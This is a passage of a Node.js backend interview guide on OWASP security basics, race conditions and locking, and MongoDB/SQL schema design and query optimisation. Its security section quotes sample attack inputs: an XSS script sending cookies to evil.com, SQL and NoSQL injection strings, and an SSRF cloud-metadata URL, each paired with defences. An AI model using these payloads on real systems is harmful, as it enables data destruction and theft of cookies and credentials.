# Part C: The Topics the Post Missed

These come up in Indian backend interviews (product companies and good startups) as often as the 12 above.

# 16. Backend Security (OWASP essentials for Node)

## 16.1 Why it matters

A single security bug can leak lakhs of users' data, and under India's **DPDP Act 2023** companies face heavy penalties. Seniors expect even freshers to know the basics below. The **OWASP Top 10** and the **OWASP API Security Top 10** are the standard lists.

## 16.2 Injection (SQL & NoSQL)

**SQL injection:**

```js
// ❌ String concatenation: input "1 OR 1=1" or "1; DROP TABLE users" becomes SQL code
pool.query(`SELECT * FROM users WHERE id = ${req.params.id}`);

// ✅ Parameterized query: input is ALWAYS treated as data, never code
pool.query('SELECT * FROM users WHERE id = $1', [req.params.id]);
```

**NoSQL injection** (MongoDB, which MERN devs often miss):

```js
// Attacker sends JSON: { "email": "admin@site.com", "password": { "$ne": null } }
// ❌ This query becomes "password NOT EQUAL null" -> TRUE -> logged in as admin!
const user = await User.findOne({ email: req.body.email, password: req.body.password });
```

Defences:

1. **Validate types** with Zod (`password: z.string()`), so an object is rejected.
2. Mongoose `sanitizeFilter: true` (`mongoose.set('sanitizeFilter', true)`) wraps user-supplied `$` operators in `$eq`.
3. Never pass `req.body` / `req.query` directly as a filter.
4. Avoid `$where` and server-side JS evaluation.

## 16.3 XSS (Cross-Site Scripting)

The attacker stores `<script>fetch('https://evil.com?c='+document.cookie)</script>` as their "name", and every visitor's browser runs it.

- React escapes output by default. **Danger zones**: `dangerouslySetInnerHTML`, `href={userInput}` (`javascript:` URLs), and server-rendered templates.
- Sanitize rich HTML with **DOMPurify** if you must accept it.
- **HttpOnly cookies** so stolen-script access to cookies isn't possible.
- A **Content-Security-Policy** header limits which scripts can run.

## 16.4 Security headers with Helmet, and CORS done right

```js
const helmet = require('helmet');
const cors = require('cors');

app.disable('x-powered-by');  // don't advertise "Express"
app.use(helmet());            // sets ~15 headers: HSTS, X-Content-Type-Options, frameguard, CSP...

// CORS: tell BROWSERS which other origins may call this API with JS.
const allowedOrigins = ['https://myshop.in', 'https://admin.myshop.in'];
app.use(cors({
  origin: (origin, cb) => {
    // allow server-to-server/no-origin requests (curl, mobile) and whitelisted sites
    if (!origin || allowedOrigins.includes(origin)) return cb(null, true);
    cb(new Error('Not allowed by CORS'));
  },
  credentials: true,  // allow cookies. Then origin can NEVER be "*"
}));
```

**CORS misunderstanding interviewers test:** CORS is **not** server protection. It's the browser protecting **users** from malicious sites reading your API responses using their cookies. Postman and curl ignore CORS completely. Real protection is authentication and authorization.

**Preflight**: for "non-simple" requests (e.g. `Content-Type: application/json`, custom headers, PUT/DELETE), the browser first sends an `OPTIONS` request asking for permission. The `cors` middleware answers it.

## 16.5 Broken authentication & authorization

(Covered in depth in Chapter 11.) Checklist:

- Rate limit login/OTP (Chapter 10). Lock out or add CAPTCHA after repeated failures.
- bcrypt/argon2 for passwords, short-lived tokens, refresh rotation.
- **Check ownership on every resource** (IDOR): `findOne({ _id, userId: req.user.id })`.
- **Mass assignment**: never `User.findByIdAndUpdate(id, req.body)`. Pick allowed fields explicitly.

```js
// ❌ user sends { "name": "Ravi", "role": "admin", "walletBalance": 999999 }
await User.findByIdAndUpdate(req.user.id, req.body);

// ✅ whitelist
const { name, avatarUrl } = updateProfileSchema.parse(req.body);
await User.findByIdAndUpdate(req.user.id, { name, avatarUrl });
```

## 16.6 Excessive data exposure

```js
// ❌ returns passwordHash, resetTokens, internal flags...
res.json(await User.findById(id));

// ✅ select only safe fields, or exclude in the schema
const userSchema = new mongoose.Schema({
  passwordHash: { type: String, select: false },  // never returned unless explicitly asked
});
res.json(await User.findById(id).select('name email avatarUrl').lean());
```

Filtering sensitive fields "on the frontend" is not security: the data is visible in the network tab.

## 16.7 SSRF (Server-Side Request Forgery)

Feature: "Import profile picture from a URL". Attacker gives `http://169.254.169.254/latest/meta-data/iam/security-credentials/`, the **cloud metadata endpoint**, and your server fetches **your AWS credentials** for them. (A famous real breach, Capital One 2019, involved SSRF.)

Defences: allowlist domains, resolve DNS and block private/internal IP ranges (10.x, 172.16-31.x, 192.168.x, 127.x, 169.254.x), disable redirects or re-check after them, and use IMDSv2 on AWS.

## 16.8 Secrets management

- Never commit `.env`. Add it to `.gitignore`. Bots scan GitHub for leaked AWS keys **within minutes**.
- Use a secrets manager in production: AWS Secrets Manager / SSM Parameter Store, Vault, Doppler, K8s Secrets.
- **Rotate** keys, and use different secrets per environment.
- If a secret leaks, **rotate it immediately**. Deleting the commit isn't enough (git history, forks, caches).

## 16.9 Other essentials

- **Dependency vulnerabilities**: `npm audit`, Dependabot/Renovate, and lockfiles committed. Supply-chain attacks on npm are real.
- **Body size limits**: `app.use(express.json({ limit: '100kb' }))` stops huge-payload DoS.
- **ReDoS**: catastrophic regexes like `/(a+)+$/` on user input can freeze the event loop. Use simple/vetted regexes or `re2`.
- **File uploads**: validate type by **magic bytes** (not the extension), limit size, store outside the web root (S3), and never execute uploads.
- **HTTPS everywhere** + HSTS.
- **Don't leak stack traces** (Chapter 3 error handler).
- **Audit logs** for sensitive actions (who changed a role, who issued a refund).
- **Least privilege**: the app's DB user shouldn't be able to `DROP DATABASE`.

## 16.10 Interview follow-ups

**Q: How do you prevent NoSQL injection in a MERN app?** Strict schema validation of types (Zod/Joi), Mongoose `sanitizeFilter`, never passing raw request objects as query filters, and avoiding `$where`.

**Q: Explain CORS vs CSRF.** CORS controls whether browser JS from another origin can *read* your responses. CSRF is an attack where another site makes the user's browser *send* a state-changing request with their cookies. A preflight helps in some cases, but CSRF defences are SameSite cookies, CSRF tokens and Origin checks.

**Q: Where should secrets live?** In a secrets manager, injected at runtime as env vars or mounted files. Never in code, images or git.

\newpage

# 17. Race Conditions, Locking & Concurrency Control

## 17.1 The problem

"Node is single-threaded, so I don't have race conditions." **Wrong.** This is one of the most common misconceptions interviewers probe.

```js
// Coupon "FIRST100" can be used 100 times
app.post('/apply-coupon', async (req, res) => {
  const coupon = await Coupon.findOne({ code: 'FIRST100' });  // await = other requests run here!
  if (coupon.usedCount >= 100) return res.status(409).json({ error: 'Coupon exhausted' });
  coupon.usedCount += 1;
  await coupon.save();                                          // and here!
  res.json({ ok: true });
});
```

Every `await` is a point where **other requests run**. With 5 pods and 1,000 concurrent requests, 150 people can redeem the coupon. This is a **check-then-act race**, the same as the lost update from Chapter 5.

```
Req A: read usedCount=99   ─┐
Req B: read usedCount=99   ─┤  both pass the check
Req A: save 100            ─┤
Req B: save 100            ─┘  result: 101 redemptions, counter says 100
```

## 17.2 The toolbox (in order of preference)

**1. Atomic conditional updates.** Push the check *into* the write. This is the simplest and fastest.

```js
const result = await Coupon.updateOne(
  { code: 'FIRST100', usedCount: { $lt: 100 } },   // condition
  { $inc: { usedCount: 1 } }                        // atomic increment
);
if (result.modifiedCount === 0) return res.status(409).json({ error: 'Coupon exhausted' });
```

**2. Unique constraints.** Let the database enforce "only once".

```js
// One redemption per user per coupon, enforced by the DB even if code has bugs
redemptionSchema.index({ couponId: 1, userId: 1 }, { unique: true });
```

**3. Optimistic concurrency (versioning).** Read, modify, and write only if nobody changed it in between.

```js
// Mongoose: increments __v and adds { __v: <old> } to the save filter
const docSchema = new mongoose.Schema({ /* ... */ }, { optimisticConcurrency: true });

try {
  const doc = await Doc.findById(id);
  doc.title = newTitle;
  await doc.save();               // throws VersionError if someone saved first
} catch (err) {
  if (err.name === 'VersionError') {
    // reload + retry, or tell the user "this was edited by someone else"
  }
}
```

**4. Pessimistic locking.** Lock rows in SQL with `SELECT ... FOR UPDATE` (Chapter 5).

**5. Distributed locks.** When the critical section isn't a single DB write. Examples: "only one instance should run this cron job", or "generate this expensive report only once".

## 17.3 Distributed lock with Redis (and its pitfalls)

```js
const crypto = require('node:crypto');

async function withLock(lockName, ttlMs, fn) {
  const key = `lock:${lockName}`;
  const token = crypto.randomUUID();     // unique owner token

  // SET NX PX = acquire only if free, auto-expire (so a crashed holder doesn't block forever)
  const acquired = await redis.set(key, token, 'PX', ttlMs, 'NX');
  if (!acquired) return { skipped: true };

  try {
    return { result: await fn() };
  } finally {
    // Release ONLY if WE still own it. Without the check, we might delete
    // a lock that expired and was taken by someone else. Lua = atomic check+delete.
    await redis.eval(
      `if redis.call('GET', KEYS[1]) == ARGV[1] then return redis.call('DEL', KEYS[1]) else return 0 end`,
      1, key, token
    );
  }
}

// Only one pod sends the daily summary, even though the cron fires on all 5 pods
cron.schedule('0 9 * * *', () => withLock('daily-summary', 10 * 60_000, sendDailySummary));
```

**Senior-level caveat:** if `fn` takes longer than the TTL (GC pause, slow network), the lock expires and a second process enters. Redis locks are **best-effort, for efficiency** (avoiding duplicate work). For **correctness** (money), combine them with a **fencing token** (an increasing number checked by the storage layer) or rely on DB constraints/transactions. Libraries: `redlock`. Alternatives: Postgres advisory locks (`pg_advisory_lock`), ZooKeeper/etcd.

## 17.4 Real-world scenario: flash sale / ticket booking (BookMyShow style)

Classic system design question: *"10,000 users try to book the last 10 seats."*

```
1. Seat hold:   UPDATE seats SET status='HELD', held_by=$user, held_until=now()+'10 min'
                WHERE show_id=$1 AND seat_no=$2 AND
                      (status='AVAILABLE' OR (status='HELD' AND held_until < now()))
                -> rowCount 0 = someone else got it
2. Payment flow with idempotency key (Ch. 6) + timeout handling (Ch. 13)
3. Confirm:     UPDATE seats SET status='BOOKED' WHERE ... AND held_by=$user AND status='HELD'
4. Expired holds become available automatically (condition in step 1) + cleanup job
5. For extreme traffic: Redis atomic DECR on an inventory counter as a fast gate
   in front of the DB, and a queue to serialize booking requests.
```

## 17.5 Security angle: race conditions are vulnerabilities

In security testing, race conditions are a whole vulnerability class ("limit overrun", "TOCTOU"). Typical findings: redeeming a gift card twice, bypassing "one vote per user", exceeding withdrawal limits, reusing a single-use password-reset token, and **bypassing the OTP attempt counter** (send 1,000 guesses in parallel before the counter increments). Every security-relevant counter and single-use token must be updated **atomically** (`INCR`, conditional `updateOne`, `DELETE ... RETURNING`), and verified with parallel-request tests.

```js
// ✅ Single-use token consumption that is race-safe: find AND delete in ONE atomic operation
const tokenDoc = await ResetToken.findOneAndDelete({ tokenHash, expiresAt: { $gt: new Date() } });
if (!tokenDoc) throw new AppError(400, 'INVALID_TOKEN', 'Link invalid or already used');
```

## 17.6 Interview follow-ups

**Q: Can Node.js have race conditions?** Yes. Not data races on memory, but **logical races** between async operations interleaving at `await` points, and across multiple processes/pods sharing a DB.

**Q: How do you ensure a cron job runs only once with multiple instances?** A distributed lock (Redis SET NX PX / DB advisory lock), or a job scheduler with unique jobs (BullMQ repeatable jobs), or a dedicated single scheduler process.

**Q: Optimistic vs pessimistic: what happens under high contention?** Optimistic causes many retries (wasted work, so it's bad under high contention). Pessimistic makes requests wait (better throughput when conflicts are frequent, but watch for deadlocks).

\newpage

# 18. Database Design, the N+1 Problem & Query Optimization

## 18.1 SQL vs NoSQL: the real answer

| Choose SQL (Postgres/MySQL) when | Choose MongoDB when |
|---|---|
| Data is relational (users ↔ orders ↔ payments) | Data is document-shaped, read together (a product with variants & specs) |
| Strong transactions/consistency are central (money) | The schema evolves fast; flexible attributes |
| Complex queries, joins, reporting | Large scale with simple access patterns, horizontal sharding built in |

"MongoDB is faster" or "SQL doesn't scale" are **myths** interviewers dislike. Both scale. Choose based on **data shape and access patterns**. Many companies use both (polyglot persistence).

## 18.2 Normalization (SQL) in one minute

- **1NF**: atomic values (no comma-separated lists in a column).
- **2NF**: no partial dependency on part of a composite key.
- **3NF**: no transitive dependency (don't store `city_name` in orders if it depends on `city_id`).

Normalize to avoid **update anomalies**. **Denormalize deliberately** for read performance (e.g. store `order.total` instead of summing items every time), and accept the cost of keeping copies in sync.

## 18.3 MongoDB schema design: embed vs reference

The rule: **"Data that is accessed together should be stored together."**

| Embed when | Reference when |
|---|---|
| One-to-few (address inside user) | One-to-many with unbounded growth (comments on a viral post) |
| The child has no meaning alone (order line items) | The child is accessed independently / shared (products in many orders) |
| Read together almost always | Frequently updated independently |
| Total size stays well under 16 MB (doc limit) | Could grow without limit |

```js
// Order embeds line items, with a SNAPSHOT of price & name at purchase time.
// Why snapshot? If the product price changes tomorrow, old invoices must not change.
const orderSchema = new mongoose.Schema({
  userId: { type: ObjectId, ref: 'User', index: true },
  items: [{
    productId: { type: ObjectId, ref: 'Product' },
    name: String,         // denormalized copy (intentional)
    unitPrice: Number,    // in paise, price AT purchase time
    qty: Number,
  }],
  totalPaise: Number,
  status: String,
}, { timestamps: true });
```

Anti-pattern: **unbounded arrays** (pushing every comment into the post document). The doc grows forever, updates get slow, and you hit the 16 MB limit. Use a separate `comments` collection with an index on `postId`.

## 18.4 The N+1 query problem (very common in interviews)

```js
// ❌ 1 query for posts + N queries for authors = 101 round trips for 100 posts
const posts = await Post.find().limit(100);
for (const post of posts) {
  post.author = await User.findById(post.authorId);  // query inside a loop!
}
```

Each query might take 2 ms, but 101 round trips add network latency and DB load. With 1,000 users it explodes.

```js
// ✅ Fix 1: batch with $in (2 queries total)
const posts = await Post.find().limit(100).lean();
const authorIds = [...new Set(posts.map(p => p.authorId.toString()))];
const authors = await User.find({ _id: { $in: authorIds } }).select('name avatarUrl').lean();
const byId = new Map(authors.map(a => [a._id.toString(), a]));
posts.forEach(p => { p.author = byId.get(p.authorId.toString()); });

// ✅ Fix 2: Mongoose populate (internally does the $in batch for you)
const posts2 = await Post.find().limit(100).populate('authorId', 'name avatarUrl').lean();

// ✅ Fix 3: $lookup aggregation (join on the server side)
// ✅ SQL: a JOIN, or WHERE id = ANY($1)
```

In GraphQL APIs, the **DataLoader** library solves N+1 by batching all loads in one tick.

Also watch for `await` inside loops in general. Independent calls can run in parallel with `Promise.all` (but cap the concurrency, e.g. with `p-limit`, so you don't overwhelm the DB).

## 18.5 Query optimization checklist

1. `explain()` every hot query (Chapter 4). Look for COLLSCAN/Seq Scan and in-memory sorts.
2. **Projection**: fetch only the needed fields (`.select()`, avoid `SELECT *`).
3. `.lean()` in Mongoose for read-only data. It skips building full documents (2 to 5× faster).
4. Avoid N+1, and batch writes (`insertMany`, `bulkWrite`).
5. Paginate with cursors (Chapter 12).
6. Cache hot reads (Chapter 8).
7. **Read replicas** for heavy reads/analytics (Chapter 23).
8. Precompute aggregates (counters, materialized views) instead of computing on every request.
9. Archive old data. Partition huge tables by time.
10. Watch slow query logs continuously.

## 18.6 Migrations

Schema changes in production must be **versioned and repeatable**: `node-pg-migrate`, Knex, Prisma Migrate, `migrate-mongo`.

**Zero-downtime changes (expand → migrate → contract):** to rename a column, (1) add the new column, (2) write to both, (3) backfill old rows in batches, (4) switch reads, (5) remove the old column later. Never rename or drop in one step while old app versions are still running.

## 18.7 Security angle: data at rest

- **Least privilege** DB users (Chapter 7) and network isolation.
- **Encryption at rest**: enable it on managed DBs/disks/backups (RDS, Atlas, EBS). For highly sensitive fields, add **application-level field encryption** (Chapter 35).
- **Data minimization**: don't collect what you don't need (DPDP's purpose limitation). Data you don't store can't leak.
- **Backups are data too**: encrypt them, restrict access, and **test restores** (ransomware and accidental deletes happen).
- **Disable server-side JavaScript in MongoDB** (`security.javascriptEnabled: false`) so `$where`/`$function` injection isn't possible.
- **Deletion**: support real erasure (DPDP right to erasure). Soft-deleted rows, backups, caches, search indexes, logs and analytics copies all hold data. Document retention per data type.

## 18.8 Interview follow-ups

**Q: What is the N+1 problem and how do you fix it?** One query to fetch a list plus one query per item for related data. Fix it with batching (`$in`/`IN`), joins/`$lookup`, populate, or DataLoader.

**Q: Embed or reference for comments on posts?** Reference (a separate collection indexed by postId). The count is unbounded and comments are paginated independently. Maybe embed the latest 3 comments as a denormalized preview.

**Q: When would you denormalize?** When reads vastly outnumber writes and the join/compute is expensive, accepting extra write logic to keep copies consistent.

\newpage
